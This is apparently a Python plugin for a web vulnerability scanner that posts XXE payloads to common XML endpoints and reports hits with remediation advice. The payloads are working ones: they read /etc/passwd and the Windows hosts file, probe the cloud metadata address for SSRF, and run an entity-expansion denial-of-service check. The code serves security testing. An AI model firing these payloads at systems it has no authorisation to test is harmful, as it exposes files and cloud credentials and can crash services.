"""
RedForge — XXE Scanner Module
Tests XML parsing endpoints for XML External Entity injection.
OWASP A05:2021 — Security Misconfiguration
"""

from backend.core.plugin_loader import BaseModule


class XXEScannerModule(BaseModule):
    MODULE_NAME = "xxe_scanner"
    MODULE_CATEGORY = "Security Misconfiguration"
    MODULE_DESCRIPTION = "Tests XML parsing endpoints for XML External Entity (XXE) injection"
    OWASP_MAPPING = "A05:2021 Security Misconfiguration"
    DEFAULT_SEVERITY = "high"

    XXE_PAYLOADS = [
        {
            "name": "Classic XXE (etc/passwd)",
            "body": '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><data>&xxe;</data></root>',
            "indicator": "root:",
        },
        {
            "name": "Classic XXE (Windows hosts)",
            "body": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/System32/drivers/etc/hosts">]><root>&xxe;</root>',
            "indicator": "localhost",
        },
        {
            "name": "XXE via parameter entity",
            "body": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/hostname"><!ENTITY callhome "%xxe;">]><root>&callhome;</root>',
            "indicator": "",
        },
        {
            "name": "XXE SSRF probe",
            "body": '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>',
            "indicator": "ami-id",
        },
        {
            "name": "Billion Laughs (DoS check)",
            "body": '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><root>&lol2;</root>',
            "indicator": "",
        },
    ]

    XML_ENDPOINTS = [
        "/api/upload", "/api/import", "/api/parse", "/api/xml",
        "/upload", "/import", "/xmlrpc.php", "/soap", "/api/soap",
        "/rss", "/feed", "/api/feed", "/api/webhook",
    ]

    async def run(self, target_url: str, config: dict | None = None) -> list[dict]:
        self.status = "running"
        self._log(f"Starting XXE scan against {target_url}")

        base = target_url.rstrip("/")
        total = len(self.XML_ENDPOINTS) * len(self.XXE_PAYLOADS) + 1
        completed = 0

        # First, check if target accepts XML at all
        xml_endpoints_found = []
        for endpoint in self.XML_ENDPOINTS:
            try:
                url = f"{base}{endpoint}"
                simple_xml = '<?xml version="1.0"?><root><test>1</test></root>'
                response = await self.request_engine.post(
                    url, content=simple_xml,
                    headers={"Content-Type": "application/xml"}
                )
                if response and response.status_code not in (404, 405, 301, 302):
                    xml_endpoints_found.append(endpoint)
                    self._log(f"XML endpoint found: {endpoint} (HTTP {response.status_code})")
            except Exception:
                pass

        completed += 1
        self.update_progress(completed / total)

        if not xml_endpoints_found:
            # Try main URL with XML content type
            xml_endpoints_found = [""]
            self._log("No dedicated XML endpoints found, testing main URL")

        # Test XXE payloads on found endpoints
        for endpoint in xml_endpoints_found:
            url = f"{base}{endpoint}" if endpoint else base

            for payload in self.XXE_PAYLOADS:
                try:
                    response = await self.request_engine.post(
                        url, content=payload["body"],
                        headers={"Content-Type": "application/xml"}
                    )

                    if response:
                        body = response.text or ""
                        indicator = payload["indicator"]

                        if indicator and indicator in body:
                            severity = "critical" if "passwd" in payload["name"] or "SSRF" in payload["name"] else "high"
                            self.add_finding(
                                title=f"XXE Injection: {payload['name']} on {endpoint or '/'}",
                                description=(
                                    f"XML External Entity injection detected on {url}. "
                                    f"The payload '{payload['name']}' successfully retrieved "
                                    f"server-side content (indicator: '{indicator}' found in response). "
                                    f"This allows reading arbitrary files and potentially SSRF."
                                ),
                                severity=severity,
                                evidence={
                                    "url": url,
                                    "payload_name": payload["name"],
                                    "payload_body": payload["body"][:200],
                                    "response_snippet": body[:500],
                                    "indicator": indicator,
                                },
                                remediation=(
                                    "Disable external entity processing in XML parsers. "
                                    "Use defusedxml library in Python, or disable DTDs in Java/PHP. "
                                    "Validate and sanitize XML input. Consider using JSON instead of XML."
                                ),
                                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
                            )
                        elif payload["name"] == "Billion Laughs (DoS check)":
                            # Check for timeout or error response
                            if response.status_code >= 500:
                                self.add_finding(
                                    title=f"XML Entity Expansion DoS on {endpoint or '/'}",
                                    description="The server crashed or returned an error when processing recursive XML entities (Billion Laughs attack).",
                                    severity="medium",
                                    evidence={"url": url, "status": response.status_code},
                                    remediation="Limit XML entity expansion depth. Disable DTD processing.",
                                    cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
                                )
                except Exception:
                    pass

                completed += 1
                self.update_progress(completed / total)

        self.status = "completed"
        self.update_progress(1.0)
        self._log(f"XXE scan complete — {len(self.findings)} findings")
        return self.findings
